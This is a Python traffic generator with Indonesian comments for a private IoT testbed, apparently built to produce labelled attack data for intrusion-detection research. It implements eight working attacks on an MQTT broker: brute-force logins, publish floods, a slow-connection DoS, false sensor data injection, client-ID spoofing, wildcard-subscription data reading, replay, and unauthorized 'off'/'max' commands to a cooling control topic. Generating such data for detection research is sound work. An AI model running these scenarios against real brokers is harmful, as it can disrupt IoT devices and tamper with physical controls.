#!/usr/bin/env python3
"""Generator trafik abnormal untuk EC2-3 (bagian 4.2 rencana1.md).

Delapan skenario, dipetakan ke daftar 12 jenis serangan di bagian 1.2.
Semua ditujukan hanya ke broker di EC2-2 (MQTT_BROKER), di dalam VPC privat.
Tidak ada skenario yang menyentuh host atau jaringan di luar testbed ini.

Pemakaian (satu skenario per proses == satu sesi, lihat 4.5 dan 2.6 Invoke-Ssm):
  python3 attacks.py brute_force --duration 120 --rate 5
  python3 attacks.py dos_flood --duration 60 --rate 200
  python3 attacks.py dos_slow --duration 120 --connections 20
  python3 attacks.py fdi --duration 120 --rate 1
  python3 attacks.py device_spoof --duration 60 --target-id sensor-temp-0
  python3 attacks.py data_exfil --duration 60
  python3 attacks.py replay --duration 60 --rate 1
  python3 attacks.py unauthorized_cmd --duration 60 --rate 1

Label dan nama skenario (kolom "Kelas label" / "Jenis di 1.2", bagian 4.2):
  brute_force       -> Brute Force (1.2 no. 1)
  dos_flood         -> DoS (1.2 no. 2), banjir publish/connect
  dos_slow          -> DoS (1.2 no. 2), koneksi lambat ditahan terbuka
  fdi               -> False Data Injection (1.2 no. 4), nilai di luar rentang wajar
  device_spoof      -> Device Spoofing (1.2 no. 6), client ID perangkat sah
  data_exfil        -> Data Exfiltration (1.2 no. 8), subscribe wildcard '#'
  replay            -> Replay Attack (1.2 no. 5), payload sah diputar ulang
  unauthorized_cmd  -> Unauthorized Command (1.2 no. 10), publish ke topik kontrol
"""
from __future__ import annotations

import argparse
import json
import random
import socket
import threading
import time

import paho.mqtt.client as mqtt

from common import BROKER_HOST, BROKER_PORT, MQTT_USER, get_mqtt_password, make_mqtt_client, session

CONTROL_TOPIC = "device/cooling/cmd"  # Topik kontrol "resmi" untuk skenario unauthorized_cmd.


def _client(client_id: str, user: str | None = None, pw: str | None = None) -> mqtt.Client:
    return make_mqtt_client(client_id=client_id, user=user, pw=pw)


# ---------------------------------------------------------------------------
# 1. Brute Force (login salah berulang)
# ---------------------------------------------------------------------------

def brute_force(duration_s: int, rate_per_s: float) -> dict:
    """CONNECT berulang dengan kata sandi salah. Broker menolak tiap percobaan (bagian 4.2)."""
    t_end = time.time() + duration_s
    attempts = 0
    while time.time() < t_end:
        cid = f"attacker-bf-{attempts}"
        c = _client(cid, user=MQTT_USER, pw="kata-sandi-salah-" + str(random.randint(0, 99999)))
        try:
            c.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
            c.loop(timeout=0.5)
        except Exception:
            pass
        finally:
            try:
                c.disconnect()
            except Exception:
                pass
        attempts += 1
        time.sleep(max(0.0, 1.0 / rate_per_s))
    return {"attempts": attempts}


# ---------------------------------------------------------------------------
# 2a. DoS - banjir publish/CONNECT
# ---------------------------------------------------------------------------

def dos_flood(duration_s: int, rate_per_s: float) -> dict:
    """Banjir publish dan CONNECT berulang dari satu mesin (DoS, bukan DDoS; bagian 4.2)."""
    client = _client("attacker-flood")
    client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    client.loop_start()
    t_end = time.time() + duration_s
    n = 0
    payload = "X" * 64
    try:
        while time.time() < t_end:
            client.publish(f"flood/topic/{n % 50}", payload, qos=0)
            n += 1
            if rate_per_s > 0:
                time.sleep(1.0 / rate_per_s)
    finally:
        client.loop_stop()
        client.disconnect()
    return {"messages_sent": n}


# ---------------------------------------------------------------------------
# 2b. DoS - koneksi lambat ditahan terbuka (slow connection / slow loris gaya MQTT)
# ---------------------------------------------------------------------------

def dos_slow(duration_s: int, n_connections: int) -> dict:
    """Banyak koneksi TCP ke port broker, CONNECT MQTT tidak pernah dikirim/selesai."""
    socks = []
    try:
        for _ in range(n_connections):
            s = socket.create_connection((BROKER_HOST, BROKER_PORT), timeout=5)
            s.settimeout(None)
            socks.append(s)
        time.sleep(duration_s)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
    return {"connections_held": len(socks)}


# ---------------------------------------------------------------------------
# 3. False Data Injection (nilai di luar rentang wajar, terlihat di payload)
# ---------------------------------------------------------------------------

def fdi(duration_s: int, rate_per_s: float) -> dict:
    """Nilai sensor jelas di luar rentang wajar (bagian 1.3 dan 4.2: hanya varian "terlihat")."""
    client = _client("attacker-fdi")
    client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    client.loop_start()
    t_end = time.time() + duration_s
    n = 0
    try:
        while time.time() < t_end:
            bad = {"temp_c": random.choice([200.0, -80.0, 999.0])}
            client.publish("sensor/temperature/0", json.dumps(bad), qos=0)
            n += 1
            time.sleep(max(0.0, 1.0 / rate_per_s))
    finally:
        client.loop_stop()
        client.disconnect()
    return {"messages_sent": n}


# ---------------------------------------------------------------------------
# 4. Device Spoofing (memakai client ID perangkat sah)
# ---------------------------------------------------------------------------

def device_spoof(duration_s: int, target_id: str) -> dict:
    """Terhubung dengan client ID milik perangkat sah di EC2-1 (bagian 4.2)."""
    client = _client(target_id)
    client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    client.loop_start()
    t_end = time.time() + duration_s
    n = 0
    try:
        while time.time() < t_end:
            client.publish("sensor/temperature/0", json.dumps({"temp_c": 24.0, "spoofed": True}), qos=0)
            n += 1
            time.sleep(2.0)
    finally:
        client.loop_stop()
        client.disconnect()
    return {"messages_sent": n, "spoofed_client_id": target_id}


# ---------------------------------------------------------------------------
# 5. Data Exfiltration (subscribe wildcard)
# ---------------------------------------------------------------------------

def data_exfil(duration_s: int) -> dict:
    """Subscribe ke '#' untuk membaca seluruh topik broker (bagian 4.2)."""
    received = {"count": 0}

    def on_message(_client, _userdata, _msg):
        received["count"] += 1

    client = _client("attacker-exfil")
    client.on_message = on_message
    client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    client.subscribe("#", qos=0)
    client.loop_start()
    try:
        time.sleep(duration_s)
    finally:
        client.loop_stop()
        client.disconnect()
    return {"messages_received": received["count"]}


# ---------------------------------------------------------------------------
# 6. Replay Attack (payload sah direkam lalu diputar ulang)
# ---------------------------------------------------------------------------

def replay(duration_s: int, rate_per_s: float) -> dict:
    """Rekam beberapa payload sah dari sensor sungguhan, lalu kirim ulang berkali-kali (bagian 4.2).

    Fase rekam memakai sisa duration_s/4 (maks 10 d), sisanya memutar ulang payload yang sama.
    """
    captured: list[str] = []

    def on_message(_client, _userdata, msg):
        captured.append(msg.payload.decode("utf-8", errors="replace"))

    rec_client = _client("attacker-replay-listener")
    rec_client.on_message = on_message
    rec_client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    rec_client.subscribe("sensor/temperature/+", qos=0)
    rec_client.loop_start()
    record_time = min(10.0, duration_s / 4.0)
    time.sleep(record_time)
    rec_client.loop_stop()
    rec_client.disconnect()

    if not captured:
        captured = [json.dumps({"temp_c": 24.0})]

    pub_client = _client("attacker-replay-sender")
    pub_client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    pub_client.loop_start()
    t_end = time.time() + (duration_s - record_time)
    n = 0
    try:
        while time.time() < t_end:
            payload = captured[n % len(captured)]
            pub_client.publish("sensor/temperature/0", payload, qos=0)
            n += 1
            time.sleep(max(0.0, 1.0 / rate_per_s))
    finally:
        pub_client.loop_stop()
        pub_client.disconnect()
    return {"captured_payloads": len(captured), "replayed": n}


# ---------------------------------------------------------------------------
# 7. Unauthorized Command (publish ke topik kontrol tanpa peran sah)
# ---------------------------------------------------------------------------

def unauthorized_cmd(duration_s: int, rate_per_s: float) -> dict:
    """Publish ke topik kontrol (CONTROL_TOPIC) dari client yang bukan pengendali sah (bagian 4.2)."""
    client = _client("attacker-unauth-ctrl")
    client.connect(BROKER_HOST, BROKER_PORT, keepalive=10)
    client.loop_start()
    t_end = time.time() + duration_s
    n = 0
    try:
        while time.time() < t_end:
            cmd = json.dumps({"cmd": random.choice(["off", "max"]), "source": "unauthorized"})
            client.publish(CONTROL_TOPIC, cmd, qos=1)
            n += 1
            time.sleep(max(0.0, 1.0 / rate_per_s))
    finally:
        client.loop_stop()
        client.disconnect()
    return {"commands_sent": n, "topic": CONTROL_TOPIC}


SCENARIOS = {
    "brute_force": (brute_force, "Brute Force"),
    "dos_flood": (dos_flood, "DoS"),
    "dos_slow": (dos_slow, "DoS"),
    "fdi": (fdi, "False Data Injection"),
    "device_spoof": (device_spoof, "Device Spoofing"),
    "data_exfil": (data_exfil, "Data Exfiltration"),
    "replay": (replay, "Replay Attack"),
    "unauthorized_cmd": (unauthorized_cmd, "Unauthorized Command"),
}


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("scenario", choices=sorted(SCENARIOS.keys()))
    ap.add_argument("--duration", type=int, default=120)
    ap.add_argument("--rate", type=float, default=5.0, help="Pesan atau percobaan per detik, bila relevan")
    ap.add_argument("--connections", type=int, default=20, help="Hanya untuk dos_slow")
    ap.add_argument("--target-id", type=str, default="sensor-temp-0", help="Hanya untuk device_spoof")
    args = ap.parse_args()

    fn, label = SCENARIOS[args.scenario]
    get_mqtt_password()  # cache password sekali di awal
    params = {"duration_s": args.duration, "rate_per_s": args.rate}

    with session(kind="attack", label=label, params=params) as rec:
        if args.scenario == "dos_slow":
            result = fn(args.duration, args.connections)
            rec.params["connections"] = args.connections
        elif args.scenario == "device_spoof":
            result = fn(args.duration, args.target_id)
            rec.params["target_id"] = args.target_id
        elif args.scenario == "data_exfil":
            result = fn(args.duration)
        else:
            result = fn(args.duration, args.rate)
        rec.params["result"] = result


if __name__ == "__main__":
    main()